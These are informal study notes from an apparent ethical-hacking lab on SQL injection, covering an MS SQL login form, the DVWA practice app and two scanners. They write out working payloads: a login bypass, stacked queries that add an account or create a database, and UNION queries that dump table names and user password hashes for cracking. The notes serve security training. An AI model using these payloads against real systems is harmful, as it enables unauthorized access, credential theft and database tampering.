# sql injection
* takes advantage of non-validated inout to pass sql commands through web app
  * understand when and how web app connects to database
  * extract basic sql injection flaws and vulnerabilities
  * include a portion of sql satatement in a web form
    * delete database
    * dump database to attacker
    * modify database
  * happens when input is incorrectly filtered
  * 

1. sql injection attacks on an MS SQL Database
* log into website using username `blah or 1=1 --` and no password
  * logs in coz 1==1
* create account username `blah'; insert into login values('juggyboy','juggy123'); --` and blank password
  * creates new login
  * new entry into the database table
* create new db `blah'; create database juggyboy; --`
* if the website is vulberable, no message is displayed and commands are executed

2. Perform blind sql injection on DVWA application
* blind sql inject is used to attack web app is vulnerable 
  * but result of injection not visible to attacker
  * attacker can ask series of true or false question to exploit the vulnerability
* finding number of rows and columns
  * enter 1 --> returns id 1
  * enter 2 --> returns id 2 etc
  * enter `3 order by 1#` --> order by column 1 etc
* `3 and 1-0 union select null, substring(@@PACK_RECEIVED,1,1)=5 #`
  * if there is error then database is MSSQL
* `3 and 1-0 union select null, substring(@@version+comment,1,1)=5 #`
  * if there is error then database is MySQL
* find version of mySQL
  * `3 and 1=0 union select null, substring(@@version,X,1)=Y #` 
  * where X and Y equal 1, 2, 3 ...
  * if x=1 and Y=5 then MySQl version starts with 5
  * if x=2 and Y='.' is second character is '.'
    * for ascii '.' `3 and 1=0 union select null, ASCII(substring(@@version,2,1))=46 #`
  * until u get version 5.5.24
  * get database name
    * `3 and 1=0 union select null, database() #`
  * get table schema
    * `3 and 1=0 union select null, TABLE_SCHEMA from INFORMATION_SCHEMA.tables #`
  * get table name
    * `3 and 1=0 union select null, TABLE_NAME from INFORMATION_SCHEMA.tables where table_schema=0x64767761 #`
  * get columns
    * `3 and 1=0 union select null, concat(table_name, 0x0a, column_name) from INFORMATION_SCHEMA.tables where .... #`
  * table has columns username and password
  * find the rows
    * `3 and 1=0 union select null, concat(user, 0x0, password) from users #`
    * 0x0 represents new line
    * displays all user name and hashed password
    * decrypt using RainbowCrack or Cain & Able

3. Testing for sql injection using WebCruiser Tool
* biggest indicted identity theft case in US
  * SQL injection
* WebCruiserWVS.exe
  * enter target site and scan
  * find vulnerabilities
  * if suseptible to sql injection then as easy as right click and launch attack


4. Scanning Web Applications using N-Stalker tool
* launch N-Stalker Free X
  * set target site and scan
  * displays summary of vulnerabilities found
